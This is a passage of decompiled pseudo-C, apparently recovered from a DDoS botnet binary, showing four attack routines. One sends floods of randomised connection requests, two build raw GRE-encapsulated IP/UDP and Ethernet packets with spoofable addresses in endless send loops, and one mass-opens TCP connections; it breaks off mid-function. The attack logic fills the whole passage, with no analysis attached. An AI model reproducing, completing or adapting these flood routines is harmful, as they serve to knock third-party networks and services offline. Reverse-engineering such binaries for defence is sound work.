  byte local_31;
  byte local_30;
  byte local_2f;
  byte local_2e;
  byte local_2d;
  byte local_2c [8];
  
  local_4e0 = FUN_0000b7d0(param_3,param_4,7,0x50);
  if (0xfffd0000 < local_4e0 * 0x10000 - 0x10000U) {
    local_4e0 = 0x50;
  }
  local_4f4 = (char *)FUN_0000aea8(param_3,param_4,0x28,0);
  local_4f0 = (char *)FUN_0000aea8(param_3,param_4,0x29,0);
  local_4ec = (char *)FUN_0000aea8(param_3,param_4,0x2b,0);
  if ((param_2 == 0 || param_1 == 0) ||
     (puVar2 = (undefined4 *)FUN_0004aa7c(0x60,4), puVar2 == (undefined4 *)0x0)) {
    return;
  }
  *puVar2 = 0xffffffff;
  iVar7 = 4;
  do {
    *(undefined4 *)(iVar7 + (int)puVar2) = 0xffffffff;
    iVar7 = iVar7 + 4;
  } while (iVar7 != 0x180);
  if ((local_4f4 == (char *)0x0) || (*local_4f4 == '\0')) {
    uVar3 = FUN_00033818();
    local_4f4 = acStack_75;
    FUN_00044878(local_4f4,0x20,DAT_0000e7dc,uVar3);
  }
  if ((local_4f0 == (char *)0x0) || (*local_4f0 == '\0')) {
    uVar3 = FUN_000497ec(*(undefined4 *)(param_2 + 0x10));
    local_4f0 = acStack_95;
    FUN_00044878(local_4f0,0x20,DAT_0000e7e0,uVar3);
  }
  if ((local_4ec == (char *)0x0) || (*local_4ec == '\0')) {
    uVar4 = FUN_00033818();
    local_4ec = acStack_d5;
    FUN_00044878(local_4ec,0x40,DAT_0000e7e8,
                 uVar4 + (uint)((ulonglong)uVar4 * (ulonglong)DAT_0000e7e4 >> 0x24) * -0x1e + 100);
  }
  iVar7 = DAT_0000e7ec;
  local_4e4 = 0;
  do {
    local_4e8 = 0;
    local_4dc = 0;
    do {
      if (*(int *)(local_4dc + (int)puVar2) < 0) {
        local_3c = FUN_00033818();
        local_3b = FUN_00033818();
        local_3a = FUN_00033818();
        local_39 = FUN_00033818();
        local_38 = FUN_00033818();
        local_37 = FUN_00033818();
        local_36 = FUN_00033818();
        local_35 = FUN_00033818();
        local_34 = FUN_00033818();
        local_33 = FUN_00033818();
        local_32 = FUN_00033818();
        local_31 = FUN_00033818();
        local_30 = FUN_00033818();
        local_2f = FUN_00033818();
        local_2e = FUN_00033818();
        local_2d = FUN_00033818();
        uVar4 = (uint)local_3b << 8 | (uint)local_3c << 0x10;
        uVar8 = (uint)local_38 << 8 | (uint)local_39 << 0x10;
        local_54 = *(undefined1 *)(iVar7 + (uVar4 >> 0xc & 0x3f));
        local_53 = *(undefined1 *)(iVar7 + ((uVar4 | local_3a) >> 6 & 0x3f));
        local_52 = *(undefined1 *)(iVar7 + (local_3a & 0x3f));
        uVar4 = (uint)local_35 << 8 | (uint)local_36 << 0x10;
        local_55 = *(undefined1 *)(iVar7 + (((uint)local_3c << 0x10) >> 0x12));
        local_51 = *(undefined1 *)(iVar7 + (((uint)local_39 << 0x10) >> 0x12));
        local_4d = *(undefined1 *)(iVar7 + (((uint)local_36 << 0x10) >> 0x12));
        local_50 = *(undefined1 *)(iVar7 + (uVar8 >> 0xc & 0x3f));
        local_4f = *(undefined1 *)(iVar7 + ((uVar8 | local_37) >> 6 & 0x3f));
        local_4e = *(undefined1 *)(iVar7 + (local_37 & 0x3f));
        local_4c = *(undefined1 *)(iVar7 + (uVar4 >> 0xc & 0x3f));
        local_4b = *(undefined1 *)(iVar7 + ((uVar4 | local_34) >> 6 & 0x3f));
        local_4a = *(undefined1 *)(iVar7 + (local_34 & 0x3f));
        uVar4 = (uint)local_2f << 8 | (uint)local_30 << 0x10;
        uVar8 = (uint)local_32 << 8 | (uint)local_33 << 0x10;
        local_44 = *(undefined1 *)(iVar7 + (uVar4 >> 0xc & 0x3f));
        local_43 = *(undefined1 *)(iVar7 + ((uVar4 | local_2e) >> 6 & 0x3f));
        local_49 = *(undefined1 *)(iVar7 + (((uint)local_33 << 0x10) >> 0x12));
        local_48 = *(undefined1 *)(iVar7 + (uVar8 >> 0xc & 0x3f));
        local_46 = *(undefined1 *)(iVar7 + (local_31 & 0x3f));
        local_42 = *(undefined1 *)(iVar7 + (local_2e & 0x3f));
        local_47 = *(undefined1 *)(iVar7 + ((uVar8 | local_31) >> 6 & 0x3f));
        local_45 = *(undefined1 *)(iVar7 + (((uint)local_30 << 0x10) >> 0x12));
        local_41 = *(undefined1 *)(iVar7 + (((uint)local_2d << 0x10) >> 0x12));
        local_40 = *(undefined1 *)(iVar7 + (((uint)local_2d << 0x10) >> 0xc & 0x3f));
        local_3d = 0;
        local_3e = 0x3d;
        local_3f = 0x3d;
        uVar4 = FUN_00044878(auStack_4d5,0x200,DAT_0000e7f4,local_4f4,local_4f0,&local_55,local_4ec,
                             local_4f0);
        if ((uVar4 < 0x200) && (0 < (int)uVar4)) {
          FUN_0003e4c4(local_4e8,param_1);
          iVar9 = FUN_0000ce28(*(undefined4 *)(extraout_r1 * 0x18 + param_2 + 0x10),local_4e0,600);
          *(int *)(local_4dc + (int)puVar2) = iVar9;
          uVar8 = 0;
          if (-1 < iVar9) {
            do {
              iVar10 = FUN_00049d30(iVar9,auStack_4d5 + uVar8,uVar4 - uVar8,0x4000);
              uVar8 = uVar8 + iVar10;
              if (iVar10 < 1) goto LAB_0000e410;
            } while ((int)uVar8 < (int)uVar4);
            if (uVar8 != uVar4) goto LAB_0000e410;
          }
        }
      }
      else {
        uVar4 = FUN_00033818();
        iVar9 = uVar4 + (uint)((ulonglong)uVar4 * (ulonglong)DAT_0000e7f0 >> 0x23) * -0x7d;
        if (iVar9 + 9 < 0x101) {
          uVar4 = FUN_00033818(uVar4,(int)((ulonglong)uVar4 * (ulonglong)DAT_0000e7f0));
          if ((uVar4 & 7) == 0) {
            local_1d5[0] = 0x89;
          }
          else {
            local_1d5[0] = 0x82;
          }
          local_1d5[1] = ~((byte)~(byte)((uint)((iVar9 + 1) * 0x2000000) >> 0x18) >> 1);
          local_2c[0] = FUN_00033818();
          local_2c[1] = FUN_00033818();
          local_2c[2] = FUN_00033818();
          local_2c[3] = FUN_00033818();
          thunk_FUN_0003cfdc(local_1d5 + 2,local_2c,4);
          if (iVar9 + 1 < 1) {
            iVar9 = 6;
          }
          else {
            iVar9 = iVar9 + 7;
            iVar10 = 6;
            do {
              bVar1 = FUN_00033818();
              local_1d5[iVar10] = local_2c[iVar10 - 6U & 3] ^ bVar1;
              iVar10 = iVar10 + 1;
            } while (iVar10 != iVar9);
            if (iVar9 < 1) goto LAB_0000e410;
          }
          uVar3 = *(undefined4 *)(local_4dc + (int)puVar2);
          iVar10 = 0;
          do {
            iVar5 = FUN_00049d30(uVar3,local_1d5 + iVar10,iVar9 - iVar10,0x4000);
            if (iVar5 < 1) {
              if ((iVar5 == 0) || (piVar6 = (int *)FUN_00042ab8(), *piVar6 != 4 && *piVar6 != 0xb))
              goto LAB_0000e410;
              break;
            }
            iVar10 = iVar10 + iVar5;
          } while (iVar10 < iVar9);
          if (iVar10 == iVar9) {
            if ((local_4e4 & 7) == 0) {
              FUN_00049af4(*(undefined4 *)(local_4dc + (int)puVar2),auStack_2d5,0x100,0x40);
            }
            goto LAB_0000e430;
          }
        }
LAB_0000e410:
        FUN_0004ce30(*(undefined4 *)(local_4dc + (int)puVar2));
        *(undefined4 *)(local_4dc + (int)puVar2) = 0xffffffff;
      }
LAB_0000e430:
      local_4e8 = local_4e8 + 1;
      local_4dc = local_4dc + 4;
    } while (local_4e8 != 0x60);
    local_4e4 = local_4e4 + 1;
  } while( true );
}

// ---------------------------------------------------------
// Function: FUN_0000e7f8 @ 0000e7f8
// ---------------------------------------------------------

void FUN_0000e7f8(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  byte bVar2;
  byte bVar3;
  char cVar4;
  char cVar5;
  undefined1 uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  undefined2 uVar10;
  short sVar11;
  int iVar12;
  uint uVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  undefined4 uVar17;
  ushort uVar18;
  uint uVar19;
  byte *pbVar20;
  uint uVar21;
  int iVar22;
  bool bVar23;
  int local_74;
  int local_70;
  uint local_48;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  int local_2c [2];
  
  iVar12 = FUN_0004aa7c(param_1,4);
  bVar2 = FUN_0000b7d0(param_3,param_4,2,0);
  uVar7 = FUN_0000b7d0(param_3,param_4,3,0xffff);
  bVar3 = FUN_0000b7d0(param_3,param_4,4,0x40);
  cVar4 = FUN_0000b7d0(param_3,param_4,5,1);
  uVar8 = FUN_0000b7d0(param_3,param_4,6,0xffff);
  uVar9 = FUN_0000b7d0(param_3,param_4,7,0xffff);
  local_48 = FUN_0000b7d0(param_3,param_4,0,0x200);
  if ((int)local_48 < 1) {
    local_48 = 1;
  }
  else if (0x578 < (int)local_48) {
    local_48 = 0x578;
  }
  cVar5 = FUN_0000b7d0(param_3,param_4,1,1);
  uVar13 = FUN_0000b7d0(param_3,param_4,0x13,0);
  iVar14 = FUN_0000b764(param_3,param_4,0x19,*DAT_0000ef00);
  if (iVar12 != 0) {
    iVar15 = FUN_00049ebc(2,3,6);
    if (iVar15 == -1) {
LAB_0000ec04:
      FUN_0004b1e0(iVar12);
    }
    else {
      local_2c[0] = 1;
      iVar16 = FUN_00049e74(iVar15,0,3,local_2c,4);
      if (iVar16 != -1) {
        uVar1 = (uint)uVar7;
        uVar13 = uVar13 & 0xff;
        local_2c[0] = 0;
        if (param_1 != 0) {
          do {
            iVar16 = local_2c[0];
            uVar17 = FUN_0004aa7c(0x5e6,1);
            *(undefined4 *)(iVar12 + iVar16 * 4) = uVar17;
            pbVar20 = *(byte **)(iVar12 + local_2c[0] * 4);
            if (pbVar20 == (byte *)0x0) {
              FUN_0004ce30(iVar15);
              iVar14 = 0;
              if (0 < local_2c[0]) {
                do {
                  FUN_0004b1e0(*(undefined4 *)(iVar12 + iVar14 * 4));
                  iVar14 = iVar14 + 1;
                } while (iVar14 < local_2c[0]);
              }
              goto LAB_0000ec04;
            }
            *pbVar20 = *pbVar20 & 0x4f | 0x40;
            iVar16 = local_48 * 0x10000 + 0x420000;
            *pbVar20 = *pbVar20 & 0xf5 | 5;
            bVar23 = cVar4 != '\0';
            *(ushort *)(pbVar20 + 2) =
                 (ushort)((uint)iVar16 >> 8) | (ushort)(byte)((uint)iVar16 >> 0x18);
            *(ushort *)(pbVar20 + 4) = uVar7 >> 8 | uVar7 << 8;
            if (bVar23) {
              pbVar20[6] = 0x40;
              pbVar20[7] = 0;
            }
            pbVar20[1] = bVar2;
            pbVar20[8] = bVar3;
            pbVar20[9] = 0x2f;
            *(int *)(pbVar20 + 0xc) = iVar14;
            *(undefined4 *)(pbVar20 + 0x10) = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
            pbVar20[0x17] = 0x58;
            pbVar20[0x16] = 0x65;
            pbVar20[0x24] = 8;
            pbVar20[0x25] = 0;
            pbVar20[0x26] = pbVar20[0x26] & 0x4f | 0x40;
            iVar16 = ((local_48 & 0xffff) + 0x1c) * 0x10000;
            uVar18 = pbVar20[0x26] & 0xfff5 | 5;
            pbVar20[0x26] = (byte)uVar18;
            *(ushort *)(pbVar20 + 0x28) =
                 (ushort)((uint)iVar16 >> 8) | (ushort)(byte)((uint)iVar16 >> 0x18);
            if (bVar23) {
              uVar18 = 0x40;
            }
            *(ushort *)(pbVar20 + 0x2a) =
                 (ushort)((~uVar1 << 0x10) >> 8) | (ushort)(byte)(~uVar1 >> 8);
            pbVar20[0x27] = bVar2;
            pbVar20[0x2e] = bVar3;
            if (bVar23) {
              *(ushort *)(pbVar20 + 0x2c) = uVar18;
            }
            pbVar20[0x2f] = 0x11;
            iVar16 = FUN_00033818();
            if (uVar13 == 0) {
              *(uint *)(pbVar20 + 0x36) = ~(iVar16 - 0x400U);
            }
            else {
              *(undefined4 *)(pbVar20 + 0x36) = *(undefined4 *)(pbVar20 + 0x10);
            }
            *(int *)(pbVar20 + 0x32) = iVar16;
            iVar16 = ((local_48 & 0xffff) + 8) * 0x10000;
            local_2c[0] = local_2c[0] + 1;
            *(ushort *)(pbVar20 + 0x3e) =
                 (ushort)((uint)iVar16 >> 8) | (ushort)(byte)((uint)iVar16 >> 0x18);
            *(ushort *)(pbVar20 + 0x3a) = uVar8 >> 8 | uVar8 << 8;
            *(ushort *)(pbVar20 + 0x3c) = uVar9 >> 8 | uVar9 << 8;
          } while (local_2c[0] < param_1);
        }
        do {
          do {
            local_70 = local_48 + 0x42;
            local_74 = local_48 + 8;
            local_2c[0] = 0;
          } while (param_1 == 0);
          do {
            iVar16 = local_2c[0] * 0x18 + param_2;
            iVar22 = *(int *)(iVar12 + local_2c[0] * 4);
            if (*(byte *)(iVar16 + 0x14) < 0x20) {
              uVar21 = *(uint *)(iVar16 + 0x10);
              uVar19 = FUN_00033818();
              uVar19 = (uVar21 >> 0x18 | (uVar21 & 0xff0000) >> 8 | (uVar21 & 0xff00) << 8 |
                       uVar21 << 0x18) + (uVar19 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14))
              ;
              *(uint *)(iVar22 + 0x10) =
                   uVar19 >> 0x18 | (uVar19 & 0xff0000) >> 8 | (uVar19 & 0xff00) << 8 |
                   uVar19 * 0x1000000;
              if (iVar14 != -1) goto LAB_0000ec7c;
LAB_0000ee48:
              uVar17 = FUN_00033818();
              *(undefined4 *)(iVar22 + 0xc) = uVar17;
              if (uVar1 != 0xffff) goto LAB_0000ec90;
LAB_0000ee64:
              sVar11 = FUN_00033818();
              *(short *)(iVar22 + 4) = sVar11;
              *(ushort *)(iVar22 + 0x2a) = ~(sVar11 - 1000U);
              if (uVar8 != 0xffff) goto LAB_0000ec9c;
LAB_0000ee8c:
              uVar10 = FUN_00033818();
              *(undefined2 *)(iVar22 + 0x3a) = uVar10;
              if (uVar9 != 0xffff) goto LAB_0000eca8;
LAB_0000eea0:
              uVar10 = FUN_00033818();
              uVar19 = uVar13;
              if (uVar13 != 0) {
                uVar19 = *(uint *)(iVar22 + 0x10);
              }
              *(undefined2 *)(iVar22 + 0x3c) = uVar10;
              if (uVar13 == 0) goto LAB_0000eebc;
              *(uint *)(iVar22 + 0x36) = uVar19;
            }
            else {
              if (iVar14 == -1) goto LAB_0000ee48;
LAB_0000ec7c:
              if (uVar1 == 0xffff) goto LAB_0000ee64;
LAB_0000ec90:
              if (uVar8 == 0xffff) goto LAB_0000ee8c;
LAB_0000ec9c:
              if (uVar9 == 0xffff) goto LAB_0000eea0;
LAB_0000eca8:
              if (uVar13 == 0) {
LAB_0000eebc:
                uVar17 = FUN_00033818();
                *(undefined4 *)(iVar22 + 0x36) = uVar17;
              }
              else {
                *(undefined4 *)(iVar22 + 0x36) = *(undefined4 *)(iVar22 + 0x10);
              }
            }
            local_30 = FUN_00033818();
            local_34 = FUN_00033818();
            local_38 = FUN_00033818();
            FUN_0003cdb0(iVar22 + 0x18,&local_30,4);
            FUN_0003cdb0(iVar22 + 0x1e,&local_34,4);
            FUN_0003cdb0(iVar22 + 0x1c,&local_38,2);
            FUN_0003cdb0(iVar22 + 0x22,(int)&local_38 + 2,2);
            if (cVar5 != '\0') {
              FUN_00033a48(iVar22 + 0x42,local_48);
            }
            uVar6 = FUN_0002d544(bVar3);
            *(undefined1 *)(iVar22 + 8) = uVar6;
            uVar6 = FUN_0002d544(bVar3);
            *(undefined2 *)(iVar22 + 10) = 0;
            *(undefined1 *)(iVar22 + 0x2e) = uVar6;
            uVar10 = FUN_0001621c(iVar22,0x14);
            *(undefined2 *)(iVar22 + 10) = uVar10;
            *(undefined2 *)(iVar22 + 0x30) = 0;
            uVar10 = FUN_0001621c(iVar22 + 0x26,0x14);
            *(undefined2 *)(iVar22 + 0x30) = uVar10;
            *(undefined2 *)(iVar22 + 0x40) = 0;
            uVar10 = FUN_0001626c(iVar22 + 0x26,iVar22 + 0x3a,*(undefined2 *)(iVar22 + 0x3e),
                                  local_74);
            uVar17 = *(undefined4 *)(iVar22 + 0x10);
            *(undefined2 *)(iVar22 + 0x40) = uVar10;
            iVar16 = local_2c[0] * 0x18 + param_2;
            *(undefined2 *)(local_2c[0] * 0x18 + param_2) = 2;
            *(undefined4 *)(iVar16 + 4) = uVar17;
            *(undefined2 *)(iVar16 + 2) = 0;
            FUN_00049dec(iVar15,iVar22,local_70,0x4000,iVar16,0x10);
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < param_1);
        } while( true );
      }
      FUN_0004ce30(iVar15);
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000ef04 @ 0000ef04
// ---------------------------------------------------------

void FUN_0000ef04(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  byte bVar2;
  byte bVar3;
  char cVar4;
  char cVar5;
  char cVar6;
  undefined1 uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  undefined2 uVar11;
  short sVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  undefined4 uVar17;
  uint uVar18;
  undefined4 extraout_r3;
  byte *pbVar19;
  uint uVar20;
  int iVar21;
  int local_74;
  int local_70;
  uint local_40;
  int local_2c [2];
  
  iVar13 = FUN_0004aa7c(param_1,4);
  bVar2 = FUN_0000b7d0(param_3,param_4,2,0);
  uVar8 = FUN_0000b7d0(param_3,param_4,3,0xffff);
  bVar3 = FUN_0000b7d0(param_3,param_4,4,0x40);
  cVar4 = FUN_0000b7d0(param_3,param_4,5,1);
  uVar9 = FUN_0000b7d0(param_3,param_4,6,0xffff);
  uVar10 = FUN_0000b7d0(param_3,param_4,7,0xffff);
  local_40 = FUN_0000b7d0(param_3,param_4,0,0x200);
  if ((int)local_40 < 1) {
    local_40 = 1;
  }
  else if (0x578 < (int)local_40) {
    local_40 = 0x578;
  }
  cVar5 = FUN_0000b7d0(param_3,param_4,1,1);
  cVar6 = FUN_0000b7d0(param_3,param_4,0x13,0);
  iVar14 = FUN_0000b764(param_3,param_4,0x19,*DAT_0000f57c);
  if (iVar13 != 0) {
    iVar15 = FUN_00049ebc(2,3,6);
    if (iVar15 == -1) {
      FUN_0004b1e0(iVar13);
    }
    else {
      local_2c[0] = 1;
      iVar16 = FUN_00049e74(iVar15,0,3,local_2c,4);
      if (iVar16 != -1) {
        uVar1 = (uint)uVar8;
        local_2c[0] = 0;
        if (param_1 != 0) {
          do {
            iVar16 = local_2c[0];
            uVar17 = FUN_0004aa7c(0x5e6,1);
            *(undefined4 *)(iVar13 + iVar16 * 4) = uVar17;
            iVar16 = local_40 * 0x10000 + 0x340000;
            pbVar19 = *(byte **)(iVar13 + local_2c[0] * 4);
            if (pbVar19 == (byte *)0x0) {
              return;
            }
            *pbVar19 = *pbVar19 & 0x4f | 0x40;
            *pbVar19 = *pbVar19 & 0xf5 | 5;
            *(ushort *)(pbVar19 + 4) = uVar8 >> 8 | uVar8 << 8;
            pbVar19[8] = bVar3;
            pbVar19[1] = bVar2;
            iVar21 = ((local_40 & 0xffff) + 0x1c) * 0x10000;
            if (cVar4 != '\0') {
              pbVar19[6] = 0x40;
              pbVar19[7] = 0;
            }
            pbVar19[9] = 0x2f;
            *(int *)(pbVar19 + 0xc) = iVar14;
            uVar17 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
            *(ushort *)(pbVar19 + 2) =
                 (ushort)((uint)iVar16 >> 8) | (ushort)(byte)((uint)iVar16 >> 0x18);
            *(undefined4 *)(pbVar19 + 0x10) = uVar17;
            pbVar19[0x17] = 0;
            pbVar19[0x16] = 8;
            pbVar19[0x18] = pbVar19[0x18] & 0x4f | 0x40;
            pbVar19[0x18] = pbVar19[0x18] & 0xf5 | 5;
            pbVar19[0x19] = bVar2;
            if (cVar4 != '\0') {
              pbVar19[0x1e] = 0x40;
              pbVar19[0x1f] = 0;
            }
            *(ushort *)(pbVar19 + 0x1a) =
                 (ushort)((uint)iVar21 >> 8) | (ushort)(byte)((uint)iVar21 >> 0x18);
            *(ushort *)(pbVar19 + 0x1c) =
                 (ushort)((~uVar1 << 0x10) >> 8) | (ushort)(byte)(~uVar1 >> 8);
            pbVar19[0x21] = 0x11;
            pbVar19[0x20] = bVar3;
            iVar16 = FUN_00033818();
            if (cVar6 == '\0') {
              *(uint *)(pbVar19 + 0x28) = ~(iVar16 - 0x400U);
            }
            else {
              *(undefined4 *)(pbVar19 + 0x28) = *(undefined4 *)(pbVar19 + 0x10);
            }
            *(int *)(pbVar19 + 0x24) = iVar16;
            iVar16 = ((local_40 & 0xffff) + 8) * 0x10000;
            local_2c[0] = local_2c[0] + 1;
            *(ushort *)(pbVar19 + 0x30) =
                 (ushort)((uint)iVar16 >> 8) | (ushort)(byte)((uint)iVar16 >> 0x18);
            *(ushort *)(pbVar19 + 0x2c) = uVar9 >> 8 | uVar9 << 8;
            *(ushort *)(pbVar19 + 0x2e) = uVar10 >> 8 | uVar10 << 8;
          } while (local_2c[0] < param_1);
        }
        do {
          do {
            local_70 = local_40 + 0x34;
            local_74 = local_40 + 8;
            local_2c[0] = 0;
          } while (param_1 == 0);
          do {
            iVar16 = local_2c[0] * 0x18 + param_2;
            iVar21 = *(int *)(iVar13 + local_2c[0] * 4);
            if (*(byte *)(iVar16 + 0x14) < 0x20) {
              uVar20 = *(uint *)(iVar16 + 0x10);
              uVar18 = FUN_00033818();
              uVar18 = (uVar20 >> 0x18 | (uVar20 & 0xff0000) >> 8 | (uVar20 & 0xff00) << 8 |
                       uVar20 << 0x18) + (uVar18 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14))
              ;
              *(uint *)(iVar21 + 0x10) =
                   uVar18 >> 0x18 | (uVar18 & 0xff0000) >> 8 | (uVar18 & 0xff00) << 8 |
                   uVar18 * 0x1000000;
              if (iVar14 == -1) goto LAB_0000f4c0;
LAB_0000f350:
              if (uVar1 != 0xffff) goto LAB_0000f364;
LAB_0000f4dc:
              sVar12 = FUN_00033818();
              *(short *)(iVar21 + 4) = sVar12;
              *(ushort *)(iVar21 + 0x1c) = ~(sVar12 - 1000U);
              if (uVar9 == 0xffff) goto LAB_0000f504;
LAB_0000f370:
              if (uVar10 != 0xffff) goto LAB_0000f378;
LAB_0000f514:
              uVar11 = FUN_00033818();
              uVar17 = extraout_r3;
              if (cVar6 != '\0') {
                uVar17 = *(undefined4 *)(iVar21 + 0x10);
              }
              *(undefined2 *)(iVar21 + 0x2e) = uVar11;
              if (cVar6 == '\0') goto LAB_0000f530;
              *(undefined4 *)(iVar21 + 0x28) = uVar17;
            }
            else {
              if (iVar14 != -1) goto LAB_0000f350;
LAB_0000f4c0:
              uVar17 = FUN_00033818();
              *(undefined4 *)(iVar21 + 0xc) = uVar17;
              if (uVar1 == 0xffff) goto LAB_0000f4dc;
LAB_0000f364:
              if (uVar9 != 0xffff) goto LAB_0000f370;
LAB_0000f504:
              uVar11 = FUN_00033818();
              *(undefined2 *)(iVar21 + 0x2c) = uVar11;
              if (uVar10 == 0xffff) goto LAB_0000f514;
LAB_0000f378:
              if (cVar6 == '\0') {
LAB_0000f530:
                uVar17 = FUN_00033818();
                *(undefined4 *)(iVar21 + 0x28) = uVar17;
              }
              else {
                *(undefined4 *)(iVar21 + 0x28) = *(undefined4 *)(iVar21 + 0x10);
              }
            }
            if (cVar5 != '\0') {
              FUN_00033a48(iVar21 + 0x34,local_40);
            }
            uVar7 = FUN_0002d544(bVar3);
            *(undefined1 *)(iVar21 + 8) = uVar7;
            uVar7 = FUN_0002d544(bVar3);
            *(undefined1 *)(iVar21 + 0x20) = uVar7;
            *(undefined2 *)(iVar21 + 10) = 0;
            uVar11 = FUN_0001621c(iVar21,0x14);
            *(undefined2 *)(iVar21 + 10) = uVar11;
            *(undefined2 *)(iVar21 + 0x22) = 0;
            uVar11 = FUN_0001621c(iVar21 + 0x18,0x14);
            *(undefined2 *)(iVar21 + 0x22) = uVar11;
            *(undefined2 *)(iVar21 + 0x32) = 0;
            uVar11 = FUN_0001626c(iVar21 + 0x18,iVar21 + 0x2c,*(undefined2 *)(iVar21 + 0x30),
                                  local_74);
            iVar16 = local_2c[0] * 0x18 + param_2;
            *(undefined4 *)(iVar16 + 4) = *(undefined4 *)(iVar21 + 0x10);
            *(undefined2 *)(iVar21 + 0x32) = uVar11;
            *(undefined2 *)(local_2c[0] * 0x18 + param_2) = 2;
            *(undefined2 *)(iVar16 + 2) = 0;
            FUN_00049dec(iVar15,iVar21,local_70,0x4000,iVar16,0x10);
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < param_1);
        } while( true );
      }
      FUN_0004ce30(iVar15);
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000f580 @ 0000f580
// ---------------------------------------------------------

void FUN_0000f580(int param_1,int param_2,undefined4 param_3,undefined4 param_4,undefined4 param_5,
                 int param_6)

{
  uint uVar1;
  char *pcVar2;
  char *pcVar3;
  char *pcVar4;
  uint *puVar5;
  int iVar6;
  uint uVar7;
  int iVar8;
  int *piVar9;
  int extraout_r1;
  int iVar10;
  uint uVar11;
  uint uVar12;
  int iVar13;
  uint *puVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  uint unaff_r9;
  int iVar18;
  char *pcVar19;
  int local_1a8;
  int local_194;
  uint local_190;
  uint local_18c;
  undefined1 local_188 [128];
  uint local_108 [32];
  undefined1 auStack_88 [64];
  undefined2 local_48;
  ushort uStack_46;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  uint local_2c [2];
  
  if (param_1 != 0) {
    uVar1 = FUN_0000b7d0(param_3,param_4,7,0x50);
    if (uVar1 * 0x10000 - 0x10000 < 0xfffd0001) {
      uVar1 = uVar1 & 0xffff;
    }
    else {
      uVar1 = 0x50;
    }
    pcVar2 = (char *)FUN_0000aea8(param_3,param_4,0x28,0);
    pcVar3 = (char *)FUN_0000aea8(param_3,param_4,0x29,0);
    pcVar4 = (char *)FUN_0000aea8(param_3,param_4,0x2b,0);
    if (param_6 == 0) {
      local_194 = param_6;
    }
    else {
      local_194 = FUN_0000b7d0(param_3,param_4,0,0x80);
      if (local_194 < 1) {
        local_194 = 1;
      }
      else if (0xbf < local_194) {
        local_194 = 0xc0;
      }
    }
    iVar13 = param_1;
    if (param_1 < 0xa0) {
      iVar13 = 0xa0;
    }
    puVar5 = (uint *)FUN_0004aa7c(iVar13,0x14);
    if (puVar5 != (uint *)0x0) {
      puVar5[4] = 0;
      puVar5[1] = 0;
      puVar5[2] = 0;
      puVar5[3] = 0;
      *puVar5 = 0xffffffff;
      iVar6 = 1;
      puVar14 = puVar5;
      do {
        iVar6 = iVar6 + 1;
        puVar14[5] = 0xffffffff;
        puVar14[6] = 0;
        puVar14[7] = 0;
        puVar14[8] = 0;
        puVar14[9] = 0;
        puVar14 = puVar14 + 5;
      } while (iVar6 != iVar13);
      local_1a8 = 0;
      do {
        local_190 = 1;
        iVar6 = 0;
        puVar14 = puVar5;
        do {
          FUN_0003e4c4(iVar6,param_1);
          uVar7 = *puVar14;
          iVar18 = extraout_r1 * 0x18 + param_2;
          if ((int)uVar7 < 0) {
            local_44 = *(undefined4 *)(iVar18 + 0x10);
            _local_48 = CONCAT22((ushort)(uVar1 >> 8) | (ushort)((uVar1 & 0xff) << 8),2);
            local_30 = 1;
            local_40 = 0;
            local_3c = 0;
            uVar7 = FUN_00049ebc(2,1,0);
            if (uVar7 == 0xffffffff) {
              *puVar14 = 0xffffffff;
            }
            else {
              FUN_00041168(uVar7,4,0x800);
              FUN_00049e74(uVar7,6,1,&local_30,4);
              iVar18 = FUN_00049970(uVar7,&local_48,0x10);
              if ((iVar18 == -1) && (piVar9 = (int *)FUN_00042ab8(), *piVar9 != 0x73)) {
                FUN_0004ce30(uVar7);
                *puVar14 = 0xffffffff;
              }
              else {
                *puVar14 = uVar7;
                if (-1 < (int)uVar7) goto LAB_0000f9d4;
              }
            }
          }
          else {
            uVar11 = puVar14[1];
            if (uVar11 == 0) {
              local_108[0] = uVar11;
              local_2c[0] = uVar11;
              local_30 = 4;
              iVar8 = 4;
              do {
                iVar15 = iVar8;
                *(undefined4 *)(iVar15 + (int)local_108) = 0;
                iVar8 = iVar15 + 4;
              } while (iVar15 + 4 != 0x80);
              local_108[uVar7 >> 5] = local_108[uVar7 >> 5] | iVar15 + -0x7b << (uVar7 & 0x1f);
              local_38 = 0;
              local_34 = 0;
              iVar8 = FUN_00041df0(uVar7 + iVar15 + -0x7b,0,local_108,0,&local_38);
              if (iVar8 != 1) goto LAB_0000f77c;
              FUN_00049a28(*puVar14,1,4,local_2c,&local_30);
              if (local_2c[0] == 0) {
                puVar14[1] = 1;
                local_190 = local_2c[0];
                goto LAB_0000f870;
              }
LAB_0000fbb4:
              if (-1 < (int)*puVar14) {
                FUN_0004ce30();
              }
              FUN_0004b1e0(puVar14[2]);
              *puVar14 = 0xffffffff;
              puVar14[4] = 0;
              puVar14[1] = 0;
              puVar14[2] = 0;
              puVar14[3] = 0;
            }
            else {
LAB_0000f870:
              uVar7 = puVar14[2];
              if (uVar7 == 0) {
                uVar7 = FUN_0004a144(0x780);
                if (uVar7 != 0) {
                  unaff_r9 = 0;
                }
                puVar14[2] = uVar7;
                local_18c = unaff_r9;
                if (uVar7 == 0) {
                  if (-1 < (int)*puVar14) {
                    FUN_0004ce30();
                  }
                  FUN_0004b1e0(puVar14[2]);
                  *puVar14 = 0xffffffff;
                  puVar14[4] = 0;
                  puVar14[1] = 0;
                  puVar14[2] = 0;
                  puVar14[3] = 0;
                  goto LAB_0000f77c;
                }
                do {
                  if ((pcVar2 == (char *)0x0) || (*pcVar2 == '\0')) {
                    local_188[0] = 0x2f;
